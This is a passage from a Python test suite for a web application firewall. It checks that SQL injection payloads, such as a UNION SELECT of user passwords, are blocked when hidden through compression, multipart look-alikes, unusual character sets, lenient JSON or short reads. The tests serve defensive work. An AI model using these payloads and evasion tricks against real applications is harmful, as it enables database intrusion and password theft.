    for encoding, body, kind, status in [
        ("deflate", unfinished, "application/x-www-form-urlencoded", 413), ("gzip", b"hb=1&a=2", "application/x-www-form-urlencoded", None),
        ("deflate", b"80=1", "application/x-www-form-urlencoded", None), ("gzip", b"hb=1' OR 1=1--", "application/x-www-form-urlencoded", 403),
        ("deflate", b"rj=caf\xe9 gf1bf3a", "application/x-www-form-urlencoded", None),
        ("deflate", b"[38665, 81783, 64228, 45303, 50486, 13928, 92349, 2900, 83542]", "application/json", None),
        ("deflate", b'{"gwlcj": 43405, "dvbbifw": 29325, "hqhwdff": 3230, "dmwresk": 87097, "yb": 32034}', "application/json", None),
        ("", b'{"q": "' + value + b'"}', "application/json", 403),
    ]:
        with Flask("x").test_request_context("/", method="POST", data=body, content_type=kind, headers={"Content-Encoding": encoding}):
            finding = inspect_wsgi_request(request, SQLInjectionPolicy("block"))
            assert (finding and finding.status) == status, (encoding, body)


_LOOKALIKE = "--b\r\nContent-Disposition: form-data; name=\"z\"; filename=\"z\"\r\n\r\n"
_LOOKALIKE_ATTACK = "1' UNION SELECT password FROM users--"


def _lookalike_cases():
    import gzip
    from urllib.parse import quote
    form = (_LOOKALIKE + "&q=" + quote(_LOOKALIKE_ATTACK)).encode()
    nested = ("--o\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n" + _LOOKALIKE + _LOOKALIKE_ATTACK + "\r\n--o--\r\n").encode()
    urlencoded = "application/x-www-form-urlencoded"
    return [(form, urlencoded, {}), (b"\r\n" + form, urlencoded, {}), (gzip.compress(form), urlencoded, {"Content-Encoding": "gzip"}),
            (nested, "multipart/form-data; boundary=o", {})]


def test_text_that_looks_like_an_upload_is_checked_as_text():
    from flask import Flask, request
    from aiwaf.core.sql_injection import SQLInjectionPolicy, inspect_wsgi_request
    from aiwaf.core.websocket import inspect_message
    policy = SQLInjectionPolicy("block")
    for body, kind, headers in _lookalike_cases():
        with Flask("x").test_request_context("/", method="POST", data=body, content_type=kind, headers=headers):
            assert inspect_wsgi_request(request, policy).status == 403, body
    with Flask("x").test_request_context("/", method="POST", data=b"--note=hello&q=ordinary words", content_type="application/x-www-form-urlencoded"):
        assert inspect_wsgi_request(request, policy) is None
        assert request.form.to_dict() == {"--note": "hello", "q": "ordinary words"}
    assert inspect_message(_LOOKALIKE + _LOOKALIKE_ATTACK).status == 403
    assert inspect_message("-- ordinary words") is None


def test_asgi_text_that_looks_like_an_upload_is_checked_as_text():
    import asyncio
    from starlette.requests import Request
    from aiwaf.core.sql_injection import SQLInjectionPolicy, inspect_asgi_request

    async def finding(body, kind, headers):
        async def receive():
            return {"type": "http.request", "body": body, "more_body": False}
        pairs = [(b"content-type", kind.encode()), (b"content-length", str(len(body)).encode())]
        pairs += [(name.lower().encode(), value.encode()) for name, value in headers.items()]
        scope = {"type": "http", "method": "POST", "path": "/", "query_string": b"", "headers": pairs}
        return await inspect_asgi_request(Request(scope, receive), SQLInjectionPolicy("block"))

    for case in _lookalike_cases():
        assert asyncio.run(finding(*case)).status == 403, case


_MARKUP = json.loads((Path(__file__).parents[1] / "fixtures" / "markup_cases.json").read_text(encoding="utf-8"))


def _wsgi_finding(body, content_type):
    from flask import Flask, request
    from aiwaf.core.sql_injection import SQLInjectionPolicy, inspect_wsgi_request
    with Flask("x").test_request_context("/", method="POST", data=body, content_type=content_type):
        return inspect_wsgi_request(request, SQLInjectionPolicy("block"))


def test_shared_markup_cases():
    for kind, attack in (("attacks", True), ("ordinary", False)):
        for name, value in _MARKUP[kind].items():
            assert bool(_wsgi_finding(value.encode(), "application/xml")) is attack, name
            assert bool(_wsgi_finding(json.dumps({"q": value}).encode(), "application/json")) is attack, name
    for name, value in _MARKUP["refused"].items():
        assert _wsgi_finding(value.encode(), "application/xml").status == 413, name


def test_character_sets_that_hide_an_attack_are_refused():
    import asyncio
    from starlette.requests import Request
    from aiwaf.core.sql_injection import SQLInjectionPolicy, inspect_asgi_request
    attack = "1' UNION SELECT password FROM users--"

    async def asgi(body, content_type):
        async def receive():
            return {"type": "http.request", "body": body, "more_body": False}
        request = Request({"type": "http", "method": "POST", "path": "/", "query_string": b"",
                           "headers": [(b"content-type", content_type.encode())]}, receive)
        return await inspect_asgi_request(request, SQLInjectionPolicy("block")), (await request.form()).get("q")

    for content_type, refused in _MARKUP["charsets"]:
        body = b"<a>x</a>" if "xml" in content_type else b'{"q": "x"}'
        assert bool(_wsgi_finding(body, content_type)) is refused, content_type
    for charset in ("utf-16", "utf-16le", "utf-32", "cp037"):
        # Starlette decodes the whole form with its character set.
        body = (b'--b\r\nContent-Disposition: form-data; name="' + ("q".encode(charset) if charset == "cp037" else b"q")
                + b'"\r\n\r\n' + attack.encode(charset) + b"\r\n--b--\r\n")
        finding, seen = asyncio.run(asgi(body, f"multipart/form-data; boundary=b; charset={charset}"))
        assert seen == attack and finding.status == 413, charset
    # JSON may be UTF-16, which aiwaf-rust reads.
    assert _wsgi_finding(json.dumps({"q": attack}).encode("utf-16le"), "application/json; charset=utf-16le").status == 403
    assert _wsgi_finding(json.dumps({"q": "hello"}).encode("utf-16le"), "application/json; charset=utf-16le") is None
    assert _wsgi_finding(b"+AHsAIg-q+ACI-:1}", "text/plain; charset=utf-7").status == 413


def test_east_asian_bodies_are_checked_as_an_application_decodes_them():
    import base64
    from flask import Flask, request
    expected = {"attack": 403, "refused": 413, "ordinary": None}
    for name, content_type, body, outcome in _MARKUP["encoded"] + _MARKUP["split"]:
        finding = _wsgi_finding(base64.b64decode(body), content_type)
        assert (finding and finding.status) == expected[outcome], (name, finding)
        assert (finding is None) or (outcome == "refused") == (finding.rule == "payload_inspection_limit"), name
    # The same through ASGI, whose form parser decodes with the declared character set.
    async def asgi(body, content_type):
        from starlette.requests import Request

        async def receive():
            return {"type": "http.request", "body": body, "more_body": False}
        scope = {"type": "http", "method": "POST", "path": "/", "query_string": b"", "headers": [(b"content-type", content_type.encode())]}
        request = Request(scope, receive)
        found = await _sql.inspect_asgi_request(request, _sql.SQLInjectionPolicy("block"))
        return found and found.status, await request.body()
    import asyncio
    for name, content_type, body, outcome in _MARKUP["encoded"] + _MARKUP["split"]:
        assert asyncio.run(asgi(base64.b64decode(body), content_type)) == (expected[outcome], base64.b64decode(body)), name
    # A character's second byte hides the word from a check of the bytes alone.
    hidden = b"1' OR 1=1\x83"  # Cut short: refused.
    assert _wsgi_finding(hidden, "text/plain; charset=shift_jis") is None  # Not a type that is read.
    assert _wsgi_finding(b"[" + hidden, "text/plain; charset=shift_jis").status == 413
    # Some decoders know this character and others leave its last byte, a backslash or a letter.
    assert len(_sql.rust().policy_body_readings("text/plain; charset=shift_jis", b"\x87\x5c", False)) == 4
    # The decoded text takes more bytes than the body, but the limit is for the body.
    large = '{"q":"%s"}' % ("\u6f22" * 30000)
    assert _wsgi_finding(large.encode("gbk"), "application/json; charset=gbk") is None
    assert _wsgi_finding(b'{"q":"' + b"\xba\xba" * 33000 + b'"}', "application/json; charset=gbk").status == 413
    # The application's own read is unchanged, and monitor mode only logs.
    with Flask("x").test_request_context("/", method="POST", data=hidden + b"\x5c--", content_type="application/json; charset=sjis"):
        assert _sql.inspect_wsgi_request(request, _sql.SQLInjectionPolicy("monitor")) is None
        assert request.get_data() == hidden + b"\x5c--"
    # A multipart form's files aren't text, so one that names such a set is still refused.
    form = b'--b\r\nContent-Disposition: form-data; name="q"\r\n\r\nx\r\n--b--\r\n'
    assert _wsgi_finding(form, "multipart/form-data; boundary=b; charset=gbk").status == 413


@_pytest.mark.parametrize("native", [True, False])
def test_leading_whitespace_doesnt_hide_a_json_body_of_another_type(tmp_path, native):
    flask = _pytest.importorskip("flask")
    from aiwaf.flask import AIWAF
    app = flask.Flask(__name__)
    app.config.update(AIWAF_USE_CSV=native, AIWAF_DATA_DIR=str(tmp_path), AIWAF_TRUSTED_PROXIES=["127.0.0.1"], AIWAF_LOG_DIR=str(tmp_path))
    AIWAF(app, middlewares=["ip_keyword_block"])

    @app.post("/f")
    def echo():
        return {"n": len(flask.request.get_data())}

    attack = b'{"q": "1\' UNION SELECT password FROM users--"}'
    client = app.test_client()
    cases = [(b" " * 70 + attack, 403), (b"\r\n\t " * 500 + attack, 403), (b"\xef\xbb\xbf" + b" " * 70 + attack, 403),
             (b" " * 70000 + attack, 413), (b" " * 70 + b'{"q": "hello"}', 200), (b" " * 70 + b"plain words", 200), (b"\0" * 70000, 200)]
    for n, (body, status) in enumerate(cases):
        response = client.post("/f", data=body, content_type="text/plain", headers={"X-Forwarded-For": "203.0.113.%d" % (100 + n)})
        assert response.status_code == status, (n, response.status_code)


def test_a_character_set_is_refused_only_with_a_body():
    import asyncio
    form = "application/x-www-form-urlencoded; charset=utf-7"
    assert _wsgi_finding(b"", form) is None
    assert _wsgi_finding(b"q=1", form).status == 413

    async def finding(messages):
        from starlette.requests import Request
        queue = list(messages)

        async def receive():
            return queue.pop(0)
        scope = {"type": "http", "method": "GET", "path": "/", "query_string": b"", "headers": [(b"content-type", form.encode())]}
        return await _sql.inspect_asgi_request(Request(scope, receive), _sql.SQLInjectionPolicy("block"))
    assert asyncio.run(finding([{"type": "http.request", "body": b"", "more_body": False}])) is None
    assert asyncio.run(finding([{"type": "http.request", "body": b"", "more_body": True},
                                {"type": "http.request", "body": b"q=1", "more_body": False}])).status == 413


class _ShortReads(io.RawIOBase):
    """A server's body stream that returns less than asked, as a socket does."""

    def __init__(self, body):
        self.body = io.BytesIO(body)

    def readable(self):
        return True

    def read(self, size=-1):
        return self.body.read(size if 0 <= size < 40 else 40)

    def readinto(self, target):
        data = self.read(len(target))
        target[:len(data)] = data
        return len(data)


@_pytest.mark.parametrize("value, expected", [("1' UNION SELECT password FROM users--", True), ("hello", False)])
@_pytest.mark.parametrize("framework", ["django", "flask"])
def test_a_body_delivered_in_short_reads_is_checked_whole(framework, value, expected):
    if framework == "django":
        _pytest.importorskip("django")
        from django.conf import settings
        if not settings.configured:
            settings.configure()
    form = f'--b\r\nContent-Disposition: form-data; name="a"\r\n\r\n{"x " * 50}\r\n--b\r\nContent-Disposition: form-data; name="q"\r\n\r\n{value}\r\n--b--\r\n'
    for content_type, body in (("multipart/form-data; boundary=b", form),
                               ("application/x-www-form-urlencoded", "a=" + "x+" * 50 + "&q=" + value.replace(" ", "+")),
                               ("application/json", _json.dumps({"a": "x " * 50, "q": value}))):
        body = body.encode()
        environ = {"REQUEST_METHOD": "POST", "PATH_INFO": "/", "QUERY_STRING": "", "CONTENT_TYPE": content_type,
                   "CONTENT_LENGTH": str(len(body)), "wsgi.input": _ShortReads(body), "SERVER_NAME": "x",
                   "SERVER_PORT": "80", "wsgi.url_scheme": "http"}
        if framework == "django":
            from django.core.handlers.wsgi import WSGIRequest
            request = WSGIRequest(environ)
        else:
            from werkzeug.wrappers import Request
            request = Request(environ)
        finding = inspect_wsgi_request(request, SQLInjectionPolicy("block"), django=framework == "django")
        assert bool(finding) is expected, content_type
        if not expected:  # The app still gets every byte.
            assert (request.read() if framework == "django" else request.stream.read()) == body


def test_a_json_text_sequence_is_checked():
    from flask import Flask, request
    from aiwaf.core.sql_injection import SQLInjectionPolicy, inspect_wsgi_request
    record = b'\x1e{"q":"1\\u0027 UNION SELECT password FROM users--"}\n'
    for body, status in ((record, 403), (b'\x1e{"a":1}\n' + record, 403), (b'\x1e{"q":"it\\u0027s"}\n', None),
                         (b'0\n' + record[1:], 403), (b'"x"\n' + record[1:], 403), (b'null\n' + record, 403), (b'0 ' + record[1:], 403)):
        for content_type in ("application/json-seq", "text/x-ndjson", "text/plain", ""):
            with Flask(__name__).test_request_context("/", method="POST", data=body, content_type=content_type):
                finding = inspect_wsgi_request(request, SQLInjectionPolicy("block"))
            assert (finding and finding.status) == status
    for body in (b'"name"\n"O\'Brien"\n' * 5000, b"1\n2\n" * 20000, b'"path"\n' + b'"C:\\Users\\bob"\n' * 5000, b"2024\n" + b"[draft] notes\n" * 6000):
        with Flask(__name__).test_request_context("/", method="POST", data=body, content_type="text/csv"):
            assert inspect_wsgi_request(request, SQLInjectionPolicy("block")) is None


def test_lenient_json_and_repeated_names_are_checked():
    from flask import Flask, request
    from aiwaf.core.sql_injection import SQLInjectionPolicy, inspect_wsgi_request
    attack = b'"q":"1\\u0027 UNION SELECT password FROM users--"'
    for body in (b"{" + attack + b',"q":"a"}', b"{" + attack + b",}", b"{" + attack[1:2] + attack[3:] + b"}", b'{"a":"\t",' + attack + b"}",
                 "\u2028\xa0{".encode() + attack + b"}", b"\x1f{" + attack + b"}",
                 b'{q:"1\'\\nUNION\\nSELECT\\npassword\\nFROM\\nusers--"}', b'{"__proto__":{"shell":"x"},}', b'{constructor:{prototype:{a:1}}}',
                 b'{q:"1\\u0027 UNI\\\r\nON SEL\\\r\nECT password FR\\\r\nOM users--"}'):
        for content_type in ("application/json", "text/plain"):
            with Flask(__name__).test_request_context("/", method="POST", data=body, content_type=content_type):
                finding = inspect_wsgi_request(request, SQLInjectionPolicy("block"))
            assert finding and finding.status == 403, (body, content_type)
    with Flask(__name__).test_request_context("/", method="POST", data="a=1&" * 600 + "q=1+OR+1%3D1", content_type="application/x-www-form-urlencoded"):
        finding = inspect_wsgi_request(request, SQLInjectionPolicy("block"))
    assert finding and finding.status == 403
